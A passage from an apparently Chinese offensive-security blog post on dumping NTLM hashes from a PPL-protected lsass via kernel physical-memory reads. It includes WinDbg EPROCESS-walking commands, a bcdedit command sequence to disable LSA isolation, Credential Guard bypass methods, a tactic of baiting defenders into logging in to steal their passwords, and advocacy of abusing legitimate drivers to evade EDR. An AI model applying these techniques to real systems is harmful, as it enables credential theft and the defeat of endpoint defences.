注意看UniqueProcessId是4，这个是system进程系统中固定的的pid，ImageFileNam就更好理解了，就是System进程的名称，图中展示的就是0xffff908a-d06ea368 和0xfffff800-786ae4e0就是双向链表中flink和blink的指针的值

![39.png](./images/41.webp)

（windbg帮我们解析出来了指针的值）

```
dq ffff908ad0685040+0x2e8 （起始地址+偏移地址拿到ActiveProcessLinks里面的值）
```

![41.png](./images/42.webp)

注意到+0x2e8 ActiveProcessLinks，这个偏移地址是0x2e8，我们必须要减去这个地址展开数据，从新回到_EPROCESS地址开头

```
dt nt!_EPROCESS  0xffff908a`d06ea368-0x2e8 -y ImageFileNam UniqueProcessId ActiveProcessLinks
```

图中显示的就是下一个进程Registry，要回溯使用blink 0xffff908a-d0685328：

![40.png](./images/43.webp)

```
dt nt!_EPROCESS  0xffff908a`d0685328-0x2e8 -y ImageFileNam UniqueProcessId ActiveProcessLinks
```

可以看到我们重新倒回来了system，如下：

![43.png](./images/44.webp)

注意系统最开始初始化有一个最初的头节点PsActiveProcessHead ，我们终于搞清楚了如何定位lsass进程的EPROCESS地址，通过走system的EPROCESS地址拿到lsass进程的EPROCESS,EPROCESS里面就有dirbase，也就是cr3，现在全部串起来了，至于如何定位只需要匹配imagefilename是“lsass”即可，我们可以完全读取lsass内存中的任意信息了！

(下图简化了，开发需要一直遍历直到找到imagename对应的字符串即可)

![29.png](./images/45.webp)

我们距离完成已经只剩下一步了解析出凭据来了，实际上这部分完全参考mimikatz了。

### 正式解析内存

我阅读了mimikaz源代码，知道了LSASS进程用对称密钥加密缓存的凭证，我们实际上是没办法直接拿到hash的，必须要解密，密钥存在 `lsasrv.dll` 的全局变量中，在内存中直接搜索一个全局变量是困难的，更好的做法是找到PE的.text里面对这个全局变量引用的代码，因为这个全局变量的位置的任意的，但是.text的代码一个dll版本的只有可能有一种映射偏移（简单的理解为PE .text直接搬进了内存）

![21.png](./images/46.webp)

一旦我们能定位引用的代码，就可以定位变量了，随后我们反汇编提取出来这个固定的.text值，把这个变成内存签名，随后我们启动内存搜索就能定位任意变量了，但是这个签名只能通杀一个范围的windows，因为不同版本的windows结构可能发生变化

![28.png](./images/47.webp)

将所有的版本的特征签名搜索出来，根据不同版本不同DLL维护出来，这样就可以通杀全版本了（是一个严重痛苦的体力活和技术活，需要一个个找dll和逆向，光找这些windows iso一个个下载安装时间都够呛了，加上去逆向估摸着至少要几周的时间，我直接使用mimikatz的偏移节约时间）：

![58.png](./images/48.webp)

完成密钥的提取就可以解密内存拿到NTLM hash了，后面都是枯燥的算法就不赘述了，代码已经上传[github](https://github.com/kaliworld/BypassPPL)，读者有兴趣可以自行阅读理解：

### 测试效果

PPL绕过截图，本身是为了绕过PPL写的：

![72.jpg](./images/49.webp)

得益于底层机制和工作原理，顺便动态bypass所有AV/EDR，截图使用被吹的最多的SentinelOne，很遗憾，这些EDR营销的“AI-powered” 在来自驱动的降维打击下没有起到任何作用：

![3.png](./images/50.webp)

还有我们的老朋友CrowfStrike EDR，营销宣称的”AI-native“，哈哈哈，一样吊打，显而易见的道理，ai没办法介入内核与底层

![70.png](./images/51.webp)

具体动态的演示视频放在我的b站上：

- <https://www.bilibili.com/video/BV1VuKQ6SEQW/>
- <https://www.bilibili.com/video/BV1VuKQ6SEDf/>

### 凭据扩展话题的闲聊

#### Credential Cuard

读者绝对或多或少听说过VBS（基于虚拟化的安全），VBS是一个硬件技术在底层驱动着Credential Cuard，Credential Cuard从硬件上完全隔离开了正常的lsass和一个影子lsass，所有需要的敏感凭据全部放置在了这个影子–lsalso里面：

![62.png](./images/52.webp)

lsalso是完全被虚拟化隔离开来的区域，意味着即使是我们的内核也无法看到这篇内存区域：

![17.png](./images/53.webp)

但是确实听说过有所谓的绕过Credential Cuard方法？我们去观摩一下目前成熟的代码，看看目前的大佬是如何绕过[Credential Cuard](https://github.com/wh0amitz/BypassCredGuard) ，它直接交换了`g_IsCredGuardEnabled` 和 `g_fParameter_UseLogonCredential` ，欺骗windows的WDigest再次启动明文机制，在patch后，后续登录的用户明文都会被记录直接放到内VTL0存里面不再放入VTL1，从而绕过了Credential Cuard：

![15.png](./images/54.webp)

当然了，旧的凭据还在，我们依然无法读取出来，有些朋友可能会说“这太鸡肋了，要有人登录啊”，当然，如果各位打CTF或者是靶场当然毫无作用，我在这里要分享一个我亲身经历的例子：在多年前某次省比赛的时候，我利用HTML走私钓鱼.zip批量发邮件，等待一段时间钓鱼上线后，我一套丝滑连招dump sam/dump lsass内存+Fscan/gogo收获了0个服务器和数据库权限，正当我感慨内网越来越安全的时候，我的CS控制台上突然看到了Rubeus的监控弹出了新的用户登录，我立刻截屏清晰的看到了有人登录进来拿360杀毒查杀这台电脑

![64.png](./images/55.webp)

我当初不清楚怎么回事，就碰碰运气拿着这个新登录的用户密码试一下权限，结果直接拿下了管理员权限，我内心？？？真牛逼啊，拿着域管理员权限来应急，谢谢蓝队大哥送的域管理员，之后就是一套连招击穿了整个内网（笑

这招是高手之间心照不宣的秘籍之一—我也会每次都故意搞出一点动静让等待防守方登录进来，随后在启用明文的机器中耐心等待几个小时拿到应急账户的密码，而大部分情况下这个应急的账户权限都非常高，哈哈哈，真实的世界远比靶场/CTF更有意思，点到为止，我们进去回去看一下关键代码，如下：

![55.png](./images/56.webp)

现在已经非常清晰了，绕过Credential Guard的前置条件是要能完全打开lsass.exe，并且能够修改这个进程区域的内存

```c
OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid) // must be fail in ppl
```

![56.png](./images/57.webp)

不要忘记了本文开头的PPL，PPL会阻止我们以完全的权限打开这个句柄，如果lsass进程没有受PPL保护自然可以使用这种技术。我使用严谨的说法是bypass PPL而不是击败PPL，驱动帮我们直接读取了物理内存，PPL的机制依然工作的很好。

上面的技术对同时启用Credential Guard和PPL的机器就无能为力了，一般安全研究员和红队正面击败Credential Guard读取出内存来是不可能的，击败Credential Guard意味至少需要Hypervisor漏洞利用或者是类似Meltdown CPU级别的漏洞，这种漏洞相当于击碎了全世界的信任，少说得化神后期乃至炼虚期的修为，作者我目前肯定是没有这个正面击败这个实力了，~~要是能击败这个我就说我自己是全世界最强也一点不夸张~~，不过我知道几种变通的绕过方法：

1. 注册表修改禁用Credential Guard，之后随后重启计算机（众所周知的方法，优点是有手就行，缺点机器重启清空原先的缓存票据情况，可能被管理员发现，而且不适合红队项目）
2. 使用[DumpGuard](https://github.com/bytewreck/DumpGuard) ，利用rpc机制直接和lsaiso沟通拿到NTLMv1/NTLMv2 （最近新出的方法，优点是只需要system权限，缺点是拿到的NTLMv1v2还是得送到hastcat去破解，不一定能破解成功）
3. 使用Rootikit技术注入被PPL保护的lsass，随后再次用类似的技术启用WDigest（顶级的方法，优点是不需要重启系统，缺点是需要一个驱动漏洞，也要和之前一样耐心等待用户登录上来）

#### UEFI 锁定 Credential Guard 和 Windows Hello 登录技术 话题

我最近有一位朋友和我分享了这样一个金融安全评估的项目，他使用上面三种都失败了：

- 他：最近怎么样？我使用XXX pacth内存，每次重启Credential Guard还是在，这是怎么回事？
- 我：最可能是UEFI锁定，你去检查一下安全启动的参数？
- 我：可能是这样，不过也有可能是EDR干扰导致每次被EDR改回来了
- ······*一段时间*
- 他：还真是，但是用rootkit注入进去按理来说应该不应该widgest都没用啊？
- 我：嗯，真奇怪，让我去查一下资料
- ·······

正好失业在家研究时间比较多，我重新完整看了一遍《深入解析windows系统操作系统 7版》，在510页我碰巧看书里面提及了windows hello登录技术：

![2.jpeg](./images/58.webp)

书中提了一嘴这个技术，windows hello在我们的家用win 11都有了，这个PIN区别于普通密码，Windows Hello PIN 由受信任的平台模块 (TPM) 芯片支持，完全在设备中的另一个硬件计算空间，lsass被彻底抛开了，也就没什么dump lsass的必要性了，OS下的lsass再也没有任何凭据了，这个进程变成了一个代理进程，身份认证的计算完全交给OS之外的空间，也就是TPM+完全独立的VTL1空间

![4.png](./images/59.webp)

- 我：……(大概把原理说了一下)
- 他：ok，那有没有办法保存凭据？虽然可以直接steal token，复用登录用户的会话，每次注销token会直接被吊销，时间太短了
- 我：kerberos还是能正常工作的吧，理论上在用户注销前导出已经有的TGT/TGS应该够用一段时间了，如果没记错可以直接续订三四天时间，还有一种时间更长方法，如果权限够应该申请ADCS证书来维持权限，具体得查资料，细节我也记不清楚了
- 他：我擦，我居然也忘记了，用户注销不会直接在域控吊销TGT/TGS，被你这么一说突然想起来了
- 我：我也才想起来，正常碰不到这么硬的环境，这种方法用的少，基本上直接就导出hash了，不常用忘记也是正常的

有个另一个朋友加入讨论反驳我，说可以绕过UEFI lock，贴来了如下命令：

```c
mountvol X: /s
copy %WINDIR%\System32\SecConfig.efi X:\EFI\Microsoft\Boot\SecConfig.efi /Y
bcdedit /create {0cb3b571-2f2e-4343-a879-d86a476d7215} /d "DebugTool" /application osloader
bcdedit /set {0cb3b571-2f2e-4343-a879-d86a476d7215} path "\EFI\Microsoft\Boot\SecConfig.efi"
bcdedit /set {bootmgr} bootsequence {0cb3b571-2f2e-4343-a879-d86a476d7215}
bcdedit /set {0cb3b571-2f2e-4343-a879-d86a476d7215} loadoptions DISABLE-LSA-ISO
bcdedit /set {0cb3b571-2f2e-4343-a879-d86a476d7215} device partition=X:
mountvol X: /d
```

这位朋友说的差点给我整不自信了，我认真查找了一下官方文档，“攻击者必须亲自在重启的机器UEFI固件界面确认”，具体请看[文档](https://learn.microsoft.com/en-us/windows/security/identity-protection/credential-guard/configure?tabs=intune#disable-credential-guard-with-uefi-lock)， 远程的黑客是没办法了，弹个UEFI告警出来生怕对面没发现吗？

### 举一反三

查阅资料的时候，看到有一位大佬写了一个[原神驱动作弊分析的文章](https://bbs.kanxue.com/thread-285580.htm)引起的我的注意，游戏驱动里面的内核反调试分析，加载这个驱动后，尝试启动内核调试器，结果直接就被剥离了。

![23.png](./images/60.webp)

大佬分析模拟执行遇到了一个问题，要独立加载这个驱动需要往注册表写下一个 `ConfigData`，这也意味着我们也必须要写这个注册表才能加载获得驱动对抗的能力，我就懒得搞了，本篇篇幅已经过长，读者有兴趣可以搞一下

![30.png](./images/61.webp)

理论上加载这个反作弊的驱动就能作用全局windows内核，阻止对这个系统进行内核调试，这听起来怎么有点像rootkit的技术？而且甚至不需要黑客自己写了，只要带上这个驱动就能获得阻止分析师调试内核的能力，还将rootkit对抗成本转移到了游戏厂商，看来这类滥用合法驱动还是rootkit的好伙伴。

### BYOAD (Bring Your Own Abusable Driver)

区别于BYOVD技术利用驱动内存类漏洞，这种滥用完全合法驱动功能的技术，不涉及任何漏洞利用，我决定将称之为：带上你的合法驱动，英文名就叫BYOAD(Bring Your Own Abusable Driver)，由于这些压根不是漏洞，所以压根就没有修复漏洞的说法，也永远不可能进Microsoft recommended driver block rules，理论上可以一直用很久，应该用个10到20年应该没问题。

虽然可以愉快的总结了，但是我突然想起来举一反三似乎还少一个，就在结尾前补充一个案列—银狐病毒早年利用手游模拟器的驱动和360的不兼容性，加载来削弱360的能力（现已经失效，被360拉黑了），似乎也可以看作一个利用完全合法的驱动对抗的例子。

### 总结

总算写完了这篇，可以看到在2026年的终端对抗已经进入神仙打架的阶段了，与其继续浪费时间在用户态下猫捉老鼠不如直接玩驱动干内核。读者如果觉的阅读困难，一头雾水或者难以理解也是正常的，因为涉及到的知识点实在是太多了，就连我作者本人也花了足足花了上千个小时，才真正理解了这些知识，作者我也很难通过一篇文章将我阅读接近百万的资料和代码压缩到一篇文章讲解的十分透彻，读者如果想要真正的理解一定要亲自逆向驱动、编写代码去实践。休息一段时间后，我后续会分享如何编写现代化的rootkit真正终结和AV/EDR的猫捉老鼠游戏，个人水平有限，如有错误及时指出。

参考资料：

<https://www.microsoftpressstore.com/articles/article.aspx?p=2201309>
<https://www.unknowncheats.me/forum/general-programming-and-reversing/319754-leak-eprocess-kprocess-usermode.html>
<https://xia0ji233.pro/2025/02/14/Game6/index.html>
<https://learn.microsoft.com/en-au/windows-hardware/drivers/debugger/converting-virtual-addresses-to-physical-addresses>
<https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/ns-processthreadsapi-process_protection_level_information>
<https://www.outflank.nl/blog/2023/12/14/mapping-virtual-to-physical-adresses-using-superfetch/>
<https://myzxcg.com/2024/03/%E5%87%A0%E7%A7%8D%E6%8C%96%E6%8E%98%E4%BB%BB%E6%84%8F%E8%AF%BB%E5%86%99%E9%A9%B1%E5%8A%A8%E7%9A%84%E6%96%B9%E6%B3%95/>
<https://de-engineer.github.io/Virtual-Address-Translation-and-structure-of-PTE/>
<https://www.geoffchappell.com/studies/windows/km/ntoskrnl/inc/api/ntexapi_x/kuser_shared_data/index.htm>
<https://codemachine.com/articles/x64_kernel_virtual_address_space_layout.html>
<https://itm4n.github.io/credential-guard-bypass/>
<https://learn.microsoft.com/zh-tw/windows/security/identity-protection/hello-for-business/how-it-works>
